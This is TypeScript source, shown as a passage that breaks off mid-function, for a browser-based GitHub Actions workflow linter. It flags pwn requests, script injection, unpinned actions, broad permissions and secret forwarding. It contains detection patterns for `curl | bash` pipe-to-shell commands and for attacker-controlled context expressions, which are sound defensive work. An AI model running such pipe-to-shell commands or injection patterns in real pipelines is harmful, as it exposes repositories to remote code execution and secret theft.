/**
 * GitHub Actions Validator — a CLIENT-SIDE, dependency-free checker that parses
 * a GitHub Actions workflow YAML and reports structural errors plus SECURITY
 * misconfigurations.
 *
 * ┌──────────────────────────────────────────────────────────────────────────┐
 * │  WHAT THIS IS                                                              │
 * │                                                                            │
 * │  A pragmatic, in-browser linter focused on the security mistakes that      │
 * │  actually leak repository write access or secrets:                         │
 * │                                                                            │
 * │    • pull_request_target + checkout of the PR head  → runs UNTRUSTED code  │
 * │      with a privileged token (the classic "pwn request").                  │
 * │    • script injection — untrusted ${{ github.event.* }} expanded straight  │
 * │      into a shell `run:` block.                                            │
 * │    • unpinned third-party actions — `uses: owner/repo@v4` / `@main` can be │
 * │      moved to malicious code; pin to a full 40-char commit SHA.            │
 * │    • over-broad or implicit permissions — `write-all` or no top-level      │
 * │      `permissions:` (the default token is broader than most jobs need).    │
 * │    • `curl … | bash` / `wget … | sh` — piping the network into a shell.    │
 * │    • secrets used in pull_request-triggered workflows (forks).             │
 * │                                                                            │
 * │  Misspelled keys, runners, names and time zones are in name-checks.ts.     │
 * │                                                                            │
 * │  It parses YAML for structure, then runs a RAW LINE SCAN to attach honest  │
 * │  line numbers to each finding (GitHub expressions and shell snippets are   │
 * │  easier to locate textually than via the parsed tree). It never throws:    │
 * │  a YAML parse failure returns { ok:false, error } with zero findings.      │
 * └──────────────────────────────────────────────────────────────────────────┘
 */

import yaml from 'js-yaml';
import { isRecord, jobNames, kept, namesBelow, type ReadNames } from './expressions';
import { JOB_KEYS, STEP_KEYS, WORKFLOW_KEYS } from './github-names';
import type { Messages } from './messages/en';
import { meantKeys, runNameChecks } from './name-checks';
import { trackPositions, type Positions } from './positions';
import type { Finding, Severity, ValidateResult } from './types';

/* ────────────────────────────────────────────────────────────────────────── *
 *  Parsed-document shapes (loose — user input is validated as we read it).
 * ────────────────────────────────────────────────────────────────────────── */

interface WorkflowStep {
  uses?: unknown;
  run?: unknown;
  with?: Record<string, unknown>;
  name?: unknown;
  id?: unknown;
  if?: unknown;
}

interface WorkflowJob {
  'runs-on'?: unknown;
  uses?: unknown;
  steps?: unknown;
  permissions?: unknown;
  needs?: unknown;
  if?: unknown;
}

/**
 * A job paired with the source lines we resolved for it. Built ONCE (see
 * `indexJobs`) and shared by the structural and security passes so every
 * per-job / per-step finding can point at its own line instead of collapsing
 * onto the job header.
 */
interface JobEntry {
  id: string;
  raw: unknown;
  /** 1-based line of the `<job-id>:` key, when locatable. */
  line?: number;
  /** Every step in document order, those inside `parallel:` groups included. */
  steps: StepList;
}

/** One step, or one step inside a `parallel:` group. */
export interface StepEntry {
  raw: unknown;
  /** "3" for a normal step, "3.2" for the second step in the group that is step 3. */
  label: string;
  /** Line of the step's own dash, else the parent step's; without one, use the job's. */
  line?: number;
}

/** The steps of a job. Jobs that share one list through a YAML alias share this object too. */
export interface StepList {
  all: StepEntry[];
  /** A number for the list. */
  no: number;
  /** The ids of the steps, in small letters. */
  ids: Set<string>;
  /** For each rule of `eachStep` the steps with a finding, once a job had the list. */
  again: StepEntry[][];
}

interface Workflow {
  on?: unknown;
  jobs?: unknown;
  permissions?: unknown;
  name?: unknown;
}

/* ────────────────────────────────────────────────────────────────────────── *
 *  Small helpers.
 * ────────────────────────────────────────────────────────────────────────── */

/** Coerce a YAML scalar that may be a string into a trimmed string (else ''). */
function asString(v: unknown): string {
  return typeof v === 'string' ? v : '';
}

/**
 * Best-effort line-referenced description of a js-yaml parse error. Mirrors the
 * AlertLint engine so error messaging is consistent across tools.
 */
function describeYamlError(e: unknown): string {
  const err = e as
    | { reason?: string; mark?: { line?: number; column?: number }; message?: string }
    | undefined;
  if (err?.reason && typeof err.mark?.line === 'number') {
    return `${err.reason} (line ${err.mark.line + 1}, column ${(err.mark.column ?? 0) + 1}).`;
  }
  return err?.message || String(e);
}

/**
 * Find the 1-based line number of the first raw line matching `pattern`, optionally
 * starting the search at `fromLine` (1-based). Returns undefined if not found.
 * Used to attach honest line numbers to findings located by text scan.
 */
function findLine(
  lines: string[],
  pattern: { test(line: string): boolean },
  fromLine = 1,
): number | undefined {
  for (let i = fromLine - 1; i < lines.length; i++) {
    if (pattern.test(lines[i])) return i + 1;
  }
  return undefined;
}

function escapeRegExp(s: string): string {
  return s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

/** The lines with a key, by the text before their first colon; made once for a file. */
const keyTables = new WeakMap<string[], Map<string, number[]>>();

/** `findLine` for a line that starts with the key `name`, however many names a file asks for. */
function findKey(lines: string[], name: string, fromLine = 1, indent = '*'): number | undefined {
  const before = (text: string) => text.split(':', 1)[0].trim();
  const table = kept(keyTables, lines, () => {
    const places = new Map<string, number[]>();
    lines.forEach((l, i) => kept(places, before(l), () => []).push(i + 1));
    return places;
  });
  const pattern = new RegExp(`^\\s${indent}${escapeRegExp(name)}\\s*:`);
  return table.get(before(name))?.find((n) => n >= fromLine && pattern.test(lines[n - 1]));
}

/** Width of a line's leading whitespace (YAML forbids tabs for indentation). */
function indentOf(line: string): number {
  return line.length - line.replace(/^[ \t]+/, '').length;
}

/** Blank lines and whole-line comments carry no structure — skip them. */
function isSkippableLine(line: string): boolean {
  return line.trim() === '' || /^\s*#/.test(line);
}

/**
 * 1-based line of a DIRECT child key of the job declared at `jobLine`.
 * Scoped by indentation so a `needs:`/`steps:` nested deeper (inside a `with:`
 * block, say) can never be mistaken for the job's own key.
 */
function findJobChildLine(
  lines: string[],
  jobLine: number | undefined,
  key: string,
): number | undefined {
  if (jobLine === undefined) return undefined;
  const jobIndent = indentOf(lines[jobLine - 1]);
  const re = new RegExp(`^\\s*${escapeRegExp(key)}\\s*:`);
  let bodyIndent = -1;
  for (let i = jobLine; i < lines.length; i++) {
    const l = lines[i];
    if (isSkippableLine(l)) continue;
    const ind = indentOf(l);
    if (ind <= jobIndent) break; // dedent → left this job's block
    if (bodyIndent === -1) bodyIndent = ind;
    if (ind === bodyIndent && re.test(l)) return i + 1;
  }
  return undefined;
}

/**
 * Resolve the 1-based source line of EACH `- ` sequence item under a job's
 * `steps:` key. YAML allows the items to sit at the same indent as `steps:` or
 * deeper, so the first item fixes the item indent and siblings must match it.
 * Returns [] when the block cannot be located — callers fall back to the job line.
 */
function findStepLines(lines: string[], jobLine: number | undefined): number[] {
  const stepsLine = findJobChildLine(lines, jobLine, 'steps');
  if (stepsLine === undefined) return [];

  const out: number[] = [];
  // The first item may not stand left of `steps:`; the others stand below it.
  let itemIndent = indentOf(lines[stepsLine - 1]);
  for (let i = stepsLine; i < lines.length; i++) {
    const l = lines[i];
    if (isSkippableLine(l)) continue;
    const ind = indentOf(l);
    if (out.length > 0 && ind > itemIndent) continue; // belongs to the step already recorded
    if (ind < itemIndent || !/^\s*-(\s|$)/.test(l)) break; // not in the list any more, or no list at all
    itemIndent = ind;
    out.push(i + 1);
  }
  return out;
}

/**
 * Pair every job with its source lines, ONCE. Job keys are searched in document
 * order from a moving cursor (falling back to a full scan below `jobs:`) so two
 * jobs never resolve to the same line.
 */
function indexJobs(wf: Workflow, lines: string[], positions: Positions): JobEntry[] {
  if (!isRecord(wf.jobs)) return [];
  const jobsLine = findLine(lines, /^\s*jobs\s*:/) ?? 1;
  let cursor = jobsLine + 1;

  const listsRead = new Map<unknown, StepList>();

  return Object.entries(wf.jobs as Record<string, unknown>).map(([id, raw]) => {
    const line = findKey(lines, id, cursor, '+') ?? findKey(lines, id, jobsLine + 1, '+');
    if (line !== undefined) cursor = line + 1;
    const list = isRecord(raw) && Array.isArray(raw.steps) ? raw.steps : [];
    const stepLines = findStepLines(lines, line);
    // Without lines of its own a list is the same for every job.
    const steps = kept(listsRead, stepLines.length > 0 ? id : list, () => {
      const all = flattenSteps(list, stepLines, positions);
      const ids = all.flatMap(({ raw }) => (isRecord(raw) && typeof raw.id === 'string' ? raw.id.toLowerCase() : []));
      return { all, no: listsRead.size, ids: new Set(ids), again: [] };
    });
    return { id, raw, line, steps };
  });
}

/**
 * List a job's steps with the steps inside `parallel:` after their group, so
 * that every step check reaches both. A group counts as one step, which leaves
 * the numbers and lines of normal steps as they are.
 */
function flattenSteps(
  steps: unknown[],
  stepLines: number[],
  positions: Positions,
): StepEntry[] {
  const out: StepEntry[] = [];
  // YAML aliases can put a list inside itself, or into a job many times over.
  const walked = new Set<unknown>();

  const walk = (
    list: unknown[],
    prefix: string,
    lineOf: (i: number) => number | undefined,
    parentLine?: number,
  ): void => {
    if (walked.has(list)) return;
    walked.add(list);
    list.forEach((raw, i) => {
      const label = `${prefix}${i + 1}`;
      const line = lineOf(i) ?? parentLine;
      out.push({ raw, label, line });
      if (isRecord(raw) && Array.isArray(raw.parallel)) {
        const children = raw.parallel;
        walk(children, `${label}.`, (n) => positions.itemLine(children, n), line);
      }
    });
  };

  walk(steps, '', (i) => stepLines[i]);
  return out;
}

type Add = (f: Finding) => void;

/**
 * Run `check` on every step of a job. What it finds depends on the step alone,
 * so of a list that another job had before, only the steps with a finding are
 * read again.
 */
function eachStep(
  { steps, line }: JobEntry,
  rule: number,
  add: Add,
  check: (step: StepEntry, line: number | undefined, add: Add) => void,
): void {
  steps.again[rule] = (steps.again[rule] ?? steps.all).filter((step) => {
    let found = false;
    check(step, step.line ?? line, (f) => {
      found = true;
      add(f);
    });
    return found;
  });
}

/* ────────────────────────────────────────────────────────────────────────── *
 *  Security-detection regexes (documented at their use sites).
 * ────────────────────────────────────────────────────────────────────────── */

/**
 * Untrusted GitHub-context expressions an attacker controls via a PR/issue/comment.
 * These are the classic script-injection vectors: their *values* are attacker
 * text, so interpolating them into a shell line lets the attacker run commands.
 * (We intentionally do NOT flag safe contexts like github.sha or github.ref_name
 * derived server-side, nor github.token.)
 */
const UNTRUSTED_CONTEXT_RE =
  /\$\{\{\s*(?:github\.event\.(?:issue|pull_request|comment|review|discussion|head_commit)?\.?(?:title|body|head_ref|label\.name|user\.login|description|message)|github\.head_ref|github\.event\.pull_request\.head\.ref|github\.event\.pull_request\.head\.label|github\.event\.pull_request\.head\.repo\.full_name|github\.event\.commits|github\.event\.pages|github\.event\.client_payload(?:\.[\w.]+)?|github\.event\.inputs\.[\w-]+|github\.event\.workflow_run\.head_branch)\b[^}]*\}\}/i;

/** Any `${{ ... }}` GitHub expression, used to scope the injection scan to run blocks. */
const ANY_EXPRESSION_RE = /\$\{\{[^}]*\}\}/;

/** `uses: owner/repo@ref` — captures owner, repo path and the ref after `@`. */
const USES_REF_RE = /^([\w.-]+)\/([\w./-]+)@(.+)$/;

/** A full 40-char (or longer, e.g. SHA-256) hex commit SHA — the safe pin target. */
const FULL_SHA_RE = /^[0-9a-f]{40,}$/i;

/** `curl … | bash` / `wget … | sh` (and `| sudo bash`, `|sh`, etc.). */
const PIPE_TO_SHELL_RE =
  /(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+)?(?:ba|z|k|da)?sh\b/i;

/* ────────────────────────────────────────────────────────────────────────── *
 *  Public API.
 * ────────────────────────────────────────────────────────────────────────── */

/**
 * Validate a GitHub Actions workflow YAML. NEVER throws: a parse failure returns
 * { ok:false, error }, an empty document returns a single structural error, and
 * any unexpected internal error is caught and surfaced as a generic error.
 */
export function validate(yamlText: string, messages: Messages): ValidateResult {
  const failed = (error: string): ValidateResult => ({
    ok: false,
    error,
    findings: [],
    summary: { errors: 0, warnings: 0, infos: 0 },
  });

  // 0. Nothing to check. The contract is `string`, but never throw even if a
  // caller passes null/undefined/non-string at runtime.
  if (typeof yamlText !== 'string' || yamlText.trim() === '') {
    return failed('Paste a GitHub Actions workflow YAML to validate.');
  }

  // 1. Parse YAML. Any failure is a line-referenced, fatal error.
  let doc: unknown;
  const { listener, positions } = trackPositions();
  try {
    doc = yaml.load(yamlText, { listener });
  } catch (e) {
    return failed(`Could not parse YAML: ${describeYamlError(e)}`);
  }

  if (!isRecord(doc)) {
    return failed(
      'The document is not a YAML mapping. A workflow must be a top-level object with `on:` and `jobs:` keys.',
    );
  }

  const lines = yamlText.split(/\r?\n/);
  const findings: Finding[] = [];
  const add = (f: Finding) => findings.push(f);

  // The contract says never throw. If a heuristic trips on unexpected input,
  // degrade gracefully to an info note rather than losing the whole run.
  const incomplete = (e: unknown) => {
    if (findings.some((f) => f.id === 'internal-analysis-incomplete')) return;
    add({
      id: 'internal-analysis-incomplete',
      severity: 'info',
      title: 'Some checks could not complete.',
      detail: `An internal check stopped early on this input (${String(e)}). Structural results above are still valid.`,
    });
  };

  let jobs: JobEntry[] = [];
  try {
    const wf = doc as Workflow;
    // Resolve job/step source lines once and share them across all passes.
    jobs = indexJobs(wf, lines, positions);
    runStructuralChecks(wf, lines, jobs, positions, add);
    runSecurityChecks(wf, lines, jobs, add);
  } catch (e) {
    incomplete(e);
  }

  // On its own, so that a fault in here cannot cost a structural or security
  // finding. Added last: `finalize` keeps the order of the findings above.
  try {
    runNameChecks(doc, jobs, lines, positions, messages, add);
  } catch (e) {
    incomplete(e);
  }

  return finalize(findings);
}

/* ────────────────────────────────────────────────────────────────────────── *
 *  Structural checks — is this a well-formed workflow at all?
 * ────────────────────────────────────────────────────────────────────────── */

/**
 * Every event GitHub can trigger a workflow on. A name outside this list is a
 * typo (`pusssh`) or an invented event, and the workflow will simply never run
 * — GitHub reports it only as a workflow-file error after you push.
 * Source: GitHub docs, "Events that trigger workflows".
 */
const KNOWN_EVENTS = new Set<string>([
  'branch_protection_rule',
  'check_run',
  'check_suite',
  'create',
  'delete',
  'deployment',
  'deployment_protection_rule',
  'deployment_status',
  'discussion',
  'discussion_comment',
  'fork',
  'gollum',
  'image_version',
  'issue_comment',
  'issues',
  'label',
  'merge_group',
  'milestone',
  'page_build',
  'project',
  'project_card',
  'project_column',
  'public',
  'pull_request',
  'pull_request_review',
  'pull_request_review_comment',
  'pull_request_target',
  'push',
  'registry_package',
  'release',
  'repository_dispatch',
  'schedule',
  'status',
  'watch',
  'workflow_call',
  'workflow_dispatch',
  'workflow_run',
]);

function runStructuralChecks(
  wf: Workflow,
  lines: string[],
  jobs: JobEntry[],
  positions: Positions,
  add: Add,
): void {
  // A workflow MUST declare a trigger. js-yaml (YAML 1.2 core schema) keeps the
  // key `on` as the string `"on"`, so `wf.on` is the trigger value directly; an
  // empty `on:` parses to null, which we treat as a missing trigger.
  const hasOn = wf.on !== undefined && wf.on !== null;
  // A misspelled key is one mistake: `unknown-key` reports it, not also "missing".
  const meant = meantKeys(wf, WORKFLOW_KEYS);
  if (!hasOn && !meant.has('on')) {
    add({
      id: 'missing-on',
      severity: 'error',
      title: 'Workflow has no `on:` trigger.',
      detail:
        'Every workflow must declare at least one event under `on:` (for example push, pull_request, or workflow_dispatch). Without it GitHub will never run the workflow.',
      line: findLine(lines, /^\s*on\s*:/),
      remediation: 'Add a top-level `on:` block, e.g. `on: [push]` or `on: { pull_request: {} }`.',
    });
  } else {
    // Every trigger name must be a real GitHub event; a typo silently means the
    // workflow never runs.
    for (const event of collectTriggers(wf.on)) {
      if (KNOWN_EVENTS.has(event)) continue;
      add({
        id: 'unknown-trigger',
        severity: 'error',
        title: `Unknown workflow trigger “${event}”.`,
        detail:
          'GitHub only accepts a fixed set of event names under `on:`. An unrecognised name (often a typo, like `pusssh` for `push`) makes the workflow file invalid, so it never runs.',
        line:
          findLine(lines, new RegExp(`\\b${escapeRegExp(event)}\\b`)) ??
          findLine(lines, /^\s*on\s*:/),
        remediation:
          'Use a documented event name such as `push`, `pull_request`, `workflow_dispatch`, `schedule`, or `workflow_call`.',
      });
    }
  }

  // A workflow MUST define jobs, and `jobs:` must be a mapping of job-id → job.
  if (wf.jobs === undefined || wf.jobs === null) {
    if (meant.has('jobs')) return;
    add({
      id: 'missing-jobs',
      severity: 'error',
      title: 'Workflow has no `jobs:`.',
      detail: 'A workflow must define at least one job under a top-level `jobs:` mapping.',
      line: findLine(lines, /^\s*jobs\s*:/),
      remediation: 'Add a `jobs:` block containing one or more job definitions.',
    });
    return; // nothing more to check without jobs
  }

  if (!isRecord(wf.jobs)) {
    add({
      id: 'jobs-not-mapping',
      severity: 'error',
      title: '`jobs:` must be a mapping of job IDs to job definitions.',
      detail: 'Found `jobs:` but it is not an object. Each key under `jobs:` is a job ID.',
      line: findLine(lines, /^\s*jobs\s*:/),
      remediation: 'Indent each job under `jobs:` as `<job-id>:` with its own `runs-on`/`steps`.',
    });
    return;
  }

  if (jobs.length === 0) {
    add({
      id: 'jobs-empty',
      severity: 'error',
      title: '`jobs:` is empty.',
      detail: 'A workflow must define at least one job.',
      line: findLine(lines, /^\s*jobs\s*:/),
      remediation: 'Add a job under `jobs:`.',
    });
    return;
  }

  const jobIds = new Set(jobs.map((j) => j.id));
  const idList = [...jobIds].join(', ');
  const triggers = collectTriggers(wf.on);
  for (const job of jobs) {
    checkJob(job, lines, jobIds, idList, triggers, positions, add);
  }
  checkNeedsCycles(jobs, lines, add);
}

/**
 * Validate `strategy:` — matrix builds are the most common shape on a real CI
 * fleet and the engine had no opinion about them at all.
 *
 * Scope is deliberately narrow: no combination expansion, no cross-product size
 * warnings. Just the five mistakes that produce a silently-wrong build.
 */
function checkStrategy(
  jobId: string,
  job: WorkflowJob,
  lines: string[],
  jobLine: number | undefined,
  positions: Positions,
  add: Add,
): void {
  const strategy = (job as { strategy?: unknown }).strategy;
  if (strategy === undefined || strategy === null) return;
  const strategyLine = findJobChildLine(lines, jobLine, 'strategy') ?? jobLine;

  // A computed matrix is opaque to static analysis. Say so once, and suppress
  // the undeclared-var check rather than emit a wall of false positives.
  const addDynamic = (line: number | undefined) =>
    add({
      id: 'matrix-dynamic-unchecked',
      severity: 'info',
      title: `Job “${jobId}” builds its matrix at runtime.`,
      detail:
        'The matrix comes from an expression (typically `fromJSON` of a previous job’s output), so this validator cannot see which keys it will have and does not check `matrix.*` references in this job.',
      line,
      remediation:
        'Nothing to fix — just be aware the matrix variables in this job are unchecked here.',
    });
  if (isExpression(strategy)) {
    addDynamic(positions.keyLine(job, 'strategy') ?? strategyLine);
    return;
  }

  if (!isRecord(strategy)) {
    add({
      id: 'strategy-shape',
      severity: 'error',
      title: `Job “${jobId}” has a \`strategy:\` that is not a mapping.`,
      detail: '`strategy:` holds `matrix:`, `fail-fast:` and `max-parallel:` keys.',
      line: strategyLine,
      remediation: 'Write `strategy:` as an object containing `matrix:`.',
    });
    return;
  }

  // fail-fast / max-parallel types. YAML quotes make "yes" a STRING, which
  // GitHub type-errors on — and which reads as correct to a human skimming it.
  const failFast = strategy['fail-fast'];
  if (failFast !== undefined && typeof failFast !== 'boolean' && !isExpression(failFast)) {
    add({
      id: 'strategy-fail-fast-type',
      severity: 'error',
      title: `Job “${jobId}” has a non-boolean \`fail-fast\`.`,
      detail:
        '`fail-fast` must be `true` or `false`. A quoted "true"/"yes" is a string, which GitHub rejects.',
      line: findJobChildLine(lines, strategyLine, 'fail-fast') ?? strategyLine,
      remediation: 'Write `fail-fast: false` without quotes.',
    });
  }
  const maxParallel = strategy['max-parallel'];
  if (
    maxParallel !== undefined &&
    !isExpression(maxParallel) &&
    (typeof maxParallel !== 'number' || !Number.isInteger(maxParallel) || maxParallel < 1)
  ) {
    add({
      id: 'strategy-max-parallel-type',
      severity: 'error',
      title: `Job “${jobId}” has a \`max-parallel\` that is not a positive whole number.`,
      detail: '`max-parallel` caps how many matrix jobs run at once, so it must be an integer ≥ 1.',
      line: findJobChildLine(lines, strategyLine, 'max-parallel') ?? strategyLine,
      remediation: 'Write `max-parallel: 4` (unquoted).',
    });
  }

  const matrix = strategy.matrix;
  if (matrix === undefined || matrix === null) return;
  const matrixLine = findJobChildLine(lines, strategyLine, 'matrix') ?? strategyLine;

  if (typeof matrix === 'string' && matrix.includes('${{')) {
    addDynamic(matrixLine);
    return;
  }

  if (!isRecord(matrix)) {
    add({
      id: 'matrix-shape',
      severity: 'error',
      title: `Job “${jobId}” has a \`matrix:\` that is not a mapping.`,
      detail: '`matrix:` maps each variable name to the list of values it takes.',
      line: matrixLine,
      remediation: 'Write `matrix:` as `var-name: [value, value]` pairs.',
    });
    return;
  }

  const facts = matrixFacts(matrix);
  if (facts.dynamic) addDynamic(positions.keyLine(matrix, 'include') ?? matrixLine);

  for (const key of facts.misshapen) {
    add({
      id: 'matrix-include-exclude-shape',
      severity: 'error',
      title: `Job “${jobId}” has a \`${key}:\` that is not a list of mappings.`,
      detail: `\`${key}:\` under a matrix is a SEQUENCE of combinations, each one an object of variable/value pairs.`,
      line: findJobChildLine(lines, matrixLine, key) ?? matrixLine,
      remediation: `Write it as \`${key}:\` followed by \`- var: value\` items.`,
    });
  }
  if (facts.dynamic) return;

  if (facts.declared.size === 0) {
    add({
      id: 'matrix-empty',
      severity: 'error',
      title: `Job “${jobId}” has a \`matrix:\` with no variables.`,
      detail: 'An empty matrix produces no jobs, so this job never runs.',
      line: matrixLine,
      remediation: 'Declare at least one `var-name: [values]` entry, or drop `strategy:`.',
    });
    return;
  }

  // Every matrix.<name> the job mentions must be declared, or it expands to an
  // empty string at runtime — the classic "why is my runs-on blank". Read from
  // expressions only (`cat matrix.json` is none); GitHub ignores the case.
  for (const reference of [...jobNames(job)].sort()) {
    const name = reference.slice(7);
    if (!reference.startsWith('matrix.') || facts.declared.has(name.toLowerCase())) continue;
    add({
      id: 'matrix-var-undeclared',
      severity: 'warning',
      title: `Job “${jobId}” uses \`matrix.${name}\`, which its matrix does not declare.`,
      detail:
        'An undeclared matrix variable expands to an empty string rather than failing, so the job runs with a blank value — a blank `runs-on:` or a command missing an argument.',
      line: matrixLine,
      remediation: `Declare \`${name}:\` under \`matrix:\` (or under an \`include:\` entry), or correct the reference. Declared here: ${facts.list}.`,
    });
  }
}

interface MatrixFacts {
  /** `include:`, or one item of it, is an expression, so it can add any name. */
  dynamic: boolean;
  /** `include` and `exclude` where they are no list of maps. */
  misshapen: string[];
  /** The declared names in small letters. */
  declared: Set<string>;
  /** The declared names for the visitor. */
  list: string;
}

const matricesRead = new WeakMap<object, MatrixFacts>();

/** What a matrix says, read once for all jobs that share it through a YAML alias. */
function matrixFacts(matrix: Record<string, unknown>): MatrixFacts {
  return kept(matricesRead, matrix, () => {
    const { include } = matrix;
    const misshapen: string[] = [];
    const names = new Set<string>();
    for (const [key, value] of Object.entries(matrix)) {
      if (key !== 'include' && key !== 'exclude') {
        names.add(key);
      } else if (!isExpression(value)) {
        // include/exclude must be lists of maps. A bare map is the common slip and
        // GitHub rejects it. An expression in place of the list or of an item is fine.
        if (!Array.isArray(value) || !value.every((v) => isRecord(v) || isExpression(v))) {
          misshapen.push(key);
        } else if (key === 'include') {
          // include may introduce variables that appear nowhere else.
          for (const k of value.filter(isRecord).flatMap(Object.keys)) names.add(k);
        }
      }
    }
    return {
      dynamic: isExpression(include) || (Array.isArray(include) && include.some(isExpression)),
      misshapen,
      declared: new Set([...names].map((n) => n.toLowerCase())),
      list: [...names].sort().join(', '),
    };
  });
}

/** The whole value is one GitHub expression. */
function isExpression(v: unknown): boolean {
  return typeof v === 'string' && /^\$\{\{[\s\S]*\}\}$/.test(v.trim());
}

/** A 40-char hex commit SHA is the only immutable ref GitHub accepts. */
function isImmutableRef(ref: string): boolean {
  return /^[0-9a-f]{40}$/i.test(ref);
}

/**
 * Checks for a job that CALLS a reusable workflow (`uses:` at job level rather
 * than step level). These were skipped wholesale, which mattered most for
 * `secrets: inherit`: under `pull_request_target` it hands every repository
 * secret to a workflow whose contents a fork can influence.
 */
function checkReusableJob(
  jobId: string,
  job: WorkflowJob,
  lines: string[],
  jobLine: number | undefined,
  triggers: Set<string>,
  add: Add,
): void {
  const uses = asString(job.uses).trim();
  const usesLine = findJobChildLine(lines, jobLine, 'uses') ?? jobLine;

  // (1) Ref pinning. A `./…` or `$/…` path is versioned with the calling repo,
  // so there is no third-party ref to pin.
  if (!uses.startsWith('./') && !uses.startsWith('$/')) {
    const at = uses.lastIndexOf('@');
    const ref = at === -1 ? '' : uses.slice(at + 1).trim();
    if (ref === '') {
      add({
        id: 'reusable-missing-ref',
        severity: 'error',
        title: `Job “${jobId}” calls a reusable workflow with no \`@ref\`.`,
        detail:
          'A cross-repository `uses:` must name a ref — GitHub cannot resolve the workflow without one.',
        line: usesLine,
        remediation: 'Append `@<full-40-char-commit-SHA>` to the workflow path.',
      });
    } else if (!isImmutableRef(ref)) {
      add({
        id: 'reusable-unpinned-ref',
        severity: 'warning',
        title: `Job “${jobId}” calls a reusable workflow pinned to “@${ref}”, which can move.`,
        detail:
          'A branch or tag ref can be repointed at different code by whoever controls that repository. The called workflow runs with your repository’s token, so a moved ref is a supply-chain foothold.',
        line: usesLine,
        remediation: `Pin to a full 40-character commit SHA, e.g. \`${uses.slice(0, at)}@8f4b7f84864484a7bf31766abe9204da3cbe65b3\`, and let Dependabot bump it.`,
      });
    }
  }

  // (2) secrets: inherit. Severity depends entirely on the trigger.
  const secrets = (job as { secrets?: unknown }).secrets;
  const inherits = typeof secrets === 'string' && secrets.trim() === 'inherit';
  const fromForkInput = triggers.has('pull_request_target') || triggers.has('workflow_run');
  if (inherits && fromForkInput) {
    add({
      id: 'reusable-secrets-inherit-prt',
      severity: 'error',
      title: `Job “${jobId}” passes \`secrets: inherit\` on a fork-influenced trigger.`,
      detail:
        '`pull_request_target` and `workflow_run` run with the base repository’s privileged token and full secret access, against input a fork controls. `secrets: inherit` forwards EVERY repository secret to the called workflow, so anything that can influence what that workflow does can exfiltrate all of them.',
      line: findJobChildLine(lines, jobLine, 'secrets') ?? usesLine,
      remediation:
        'Pass only the specific secrets the callee needs — `secrets:\\n  NPM_TOKEN: ${{ secrets.NPM_TOKEN }}` — or move the job to a `pull_request` trigger, which has no secret access from forks.',
    });
  } else if (inherits) {
    add({
      id: 'reusable-secrets-inherit',
      severity: 'info',
      title: `Job “${jobId}” passes \`secrets: inherit\`.`,
      detail:
        'The called workflow receives every secret this repository has, not just the ones it uses. That is usually more than it needs.',
      line: findJobChildLine(lines, jobLine, 'secrets') ?? usesLine,
      remediation: 'List the individual secrets the called workflow actually reads.',
    });
  }

  // (3) Shapes. `with:` must be a map; `secrets:` a map or the literal inherit.
  if (job['with' as keyof WorkflowJob] !== undefined && !isRecord((job as { with?: unknown }).with)) {
    add({
      id: 'reusable-with-shape',
      severity: 'error',
      title: `Job “${jobId}” has a \`with:\` that is not a mapping.`,
      detail: '`with:` passes named inputs to the called workflow, so it must be a key/value map.',
      line: findJobChildLine(lines, jobLine, 'with') ?? usesLine,
      remediation: 'Write `with:` as `input-name: value` pairs.',
    });
  }
  if (secrets !== undefined && secrets !== null && !inherits && !isRecord(secrets)) {
    add({
      id: 'reusable-secrets-shape',
      severity: 'error',
      title: `Job “${jobId}” has a \`secrets:\` that is neither a mapping nor \`inherit\`.`,
      detail: '`secrets:` must be a key/value map, or the single word `inherit`.',
      line: findJobChildLine(lines, jobLine, 'secrets') ?? usesLine,
      remediation: 'Write `secrets:` as `SECRET_NAME: ${{ secrets.SECRET_NAME }}` pairs.',
    });
  }

  // (4) Keys GitHub forbids alongside a job-level `uses:`. `needs`, `if`,
  // `permissions`, `strategy` and `concurrency` ARE allowed — do not flag them.
  const FORBIDDEN = ['steps', 'runs-on', 'container', 'services', 'environment', 'env', 'defaults'];
  const present = FORBIDDEN.filter((k) => (job as Record<string, unknown>)[k] !== undefined);
  if (present.length > 0) {
    add({
      id: 'reusable-forbidden-keys',
      severity: 'error',
      title: `Job “${jobId}” uses a reusable workflow but also sets \`${present.join('`, `')}\`.`,
      detail:
        'A job that calls a reusable workflow delegates execution entirely. GitHub rejects the workflow if it also carries run-level keys.',
      line: usesLine,
      remediation: `Remove \`${present.join('`, `')}\` from this job — set them inside the called workflow instead.`,
    });
  }
}

/**
 * Detect cycles in the `needs:` graph. GitHub rejects a workflow whose job
 * graph contains one, so NOTHING in the file runs — but a per-job membership
 * check (which is all this engine had) sees every edge as valid and passes it.
 *
 * Iterative depth-first search: the job graph comes from untrusted YAML, so a
 * pathological file must not blow the call stack. One finding per distinct
 * cycle, not per member.
 */
function checkNeedsCycles(jobs: JobEntry[], lines: string[], add: Add): void {
  const byId = new Map(jobs.map((job) => [job.id, job]));
  /** `open` while the job is on the current path, `done` when all it needs was followed. */
  const state = new Map<string, 'open' | 'done'>();
  const reported = new Set<string>();

  for (const start of byId.keys()) {
    const path: { id: string; deps: Iterator<string> }[] = [];
    const enter = (id: string): void => {
      if (state.has(id)) return;
      state.set(id, 'open');
      const raw = byId.get(id)?.raw;
      // Edges to jobs that do not exist are already reported as
      // `job-needs-unknown`; following them here would turn one typo into two
      // findings, and they cannot form a cycle anyway.
      const deps = toStringList(isRecord(raw) && raw.needs).filter((d) => byId.has(d));
      path.push({ id, deps: deps.values() });
    };
    enter(start);

    for (let top = path.at(-1); top; top = path.at(-1)) {
      const { value: dep, done } = top.deps.next();
      if (done) {
        state.set(top.id, 'done');
        path.pop();
      } else if (state.get(dep) !== 'open') {
        enter(dep);
      } else {
        // Back edge: everything from `dep` onward on the current path is the cycle.
        const ids = path.map((p) => p.id);
        const cycle = [...ids.slice(ids.indexOf(dep)), dep];
        // Rotations of one cycle are the same cycle — key on the sorted set.
        const key = [...new Set(cycle)].sort().join('|');
        if (reported.has(key)) continue;
        reported.add(key);
        const line = byId.get(dep)?.line;
        add({
          id: 'job-needs-cycle',
          severity: 'error',
          title: `Jobs depend on each other in a loop: ${cycle.join(' → ')}.`,
          detail:
            'GitHub rejects a workflow whose `needs:` graph contains a cycle. The whole file is invalid, so no job in it runs — not just the ones in the loop.',
          line: findJobChildLine(lines, line, 'needs') ?? line,
          remediation: `Break the loop: one of these jobs must not need the other. If they genuinely need to share data, have both depend on a third job instead.`,
        });
      }
    }
  }
}

function checkJob(
  entry: JobEntry,
  lines: string[],
  jobIds: Set<string>,
  idList: string,
  triggers: Set<string>,
